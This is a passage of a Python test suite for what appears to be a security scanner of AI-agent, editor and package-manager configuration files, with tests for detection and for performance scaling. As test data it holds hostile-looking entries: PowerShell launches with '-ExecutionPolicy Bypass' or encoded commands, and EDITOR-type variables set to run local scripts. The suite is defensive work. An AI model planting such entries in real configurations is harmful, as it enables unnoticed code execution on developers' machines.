                      "Bash(sudo -uroot ls:*)", "Bash(FOO='bash x' ls:*)", "Bash(npm*)", "Bash(sh -c 'ls')", "Bash(make -j:*)", "BashOutput"):
            with self.subTest(entry):
                self.assertFalse(self.allowed(entry))


class SmallOnes(unittest.TestCase):
    def test_powershell_short_forms(self):
        """L9."""
        for cmd in ("pwsh -com x", "pwsh -en AAAA", "pwsh -CommandWithArgs x",
                         "pwsh -File ./x.ps1", "pwsh -ExecutionPolicy Bypass ./x.ps1",
                         "pwsh -Config x ./x.ps1"):
            with self.subTest(cmd):
                self.assertEqual(got(report({CLAUDE: hook(command=cmd)}), "TP111"), {("TP111", CLAUDE)})

    def test_editor_variables(self):
        def flagged(name, val):
            return ("TP112", CLAUDE) in got(report({CLAUDE: {"env": {name: val}}}))
        for name in ("EDITOR", "GIT_EDITOR", "VISUAL", "GIT_SEQUENCE_EDITOR"):
            for val in ("./x", "sh -c ./x", "vim -c '!./x'", "node x.js"):
                self.assertTrue(flagged(name, val), (name, val))
            for val in ("vim", "code --wait", "/usr/bin/nano", "true", "", " emacs -nw "):
                self.assertFalse(flagged(name, val), (name, val))
        for val in (" cat ", "less  -R -X "):
            self.assertFalse(flagged("PAGER", val), val)


class Growth(unittest.TestCase):
    """N3 and L1: doubling the input about doubles the time, whatever the input holds."""

    CASES = {
        "blank pager": (CLAUDE, lambda n: json.dumps({"env": {"PAGER": " " * n + "x"}})),
        "settings word": (".vscode/settings.json", lambda n: '"' + "yolo" * (n // 4)),
        "settings keys": (".vscode/settings.json", lambda n: '"yolo" ' * (n // 7)),
        "open strings": (TASKS, lambda n: '"a\r' * (n // 3)),
        "toml backslashes": (CODEX, lambda n: 'a = """' + "\\ \n" * (n // 3) + '"""'),
        "toml blank escape": (CODEX, lambda n: 'a = """\\' + " " * n + '"""'),
        "allow rule": (CLAUDE, lambda n: json.dumps({"permissions": {"allow": ["Bash(%s*)" % ("A=1 sudo -E " * (n // 12))]}})),
        "front matter": (AGENT, lambda n: "---\n" + "hooks:\n" * (n // 7)),
        "encoded URLs on one line": ("a.md", lambda n: ('`"%s"` ' % HIDDEN_URL) * (n // 49)),
        "front matter on one line": (AGENT, lambda n: "---\n&a " + "hooks: " * (n // 7) + "\n---\n"),
        "front matter aliases": (AGENT, lambda n: "---\n" + "hooks: *a\n" * (n // 10) + "---\n"),
        "npm list": (".npmrc", lambda n: "before[]\n" * (n // 9)),
        "npm variables": (".npmrc", lambda n: "${" * (n // 4) + "\n" + "${X}" * (n // 8) + "=1\n"),
        "yarn plugins": (".yarnrc.yml", lambda n: "path: a\n" * (n // 8)),
        "server address": (".mcp.json", lambda n: json.dumps({"mcpServers": {"x": {"url": "x://" + "a" * n + "\nb"}}})),
        "startup component": (".idea/a.xml", lambda n: '<component name="' + "Startup" * (n // 7)),
        "run configuration": (".idea/a.xml", lambda n: "<configuration " + 'type="js.build_tools.npm" ' * (n // 26)),
        "yarn lock": ("yarn.lock", lambda n: '  resolution: "' + "@https:" * (n // 7)),
        "git includes": (".git/config", lambda n: "[include]\n" + "path = config\n" * (n // 14)),
        "npm settings": (".npmrc", lambda n: "ignore-scripts=\\;" * (n // 17)),
    }

    def test_time_grows_with_size(self):
        for label, (rel, make) in self.CASES.items():
            with self.subTest(label):
                times = []
                for n in (150_000, 300_000):
                    t = time.process_time()
                    report({rel: make(n)})
                    times.append(time.process_time() - t)
                # 0.3 s of slack for a busy machine; a quadratic step takes far longer than that here.
                self.assertLess(times[1], times[0] * 3 + 0.3 * SLOW, times)
                self.assertLess(times[1], 30)      # each of the 37,500 plugins is listed


if __name__ == "__main__":
    unittest.main()
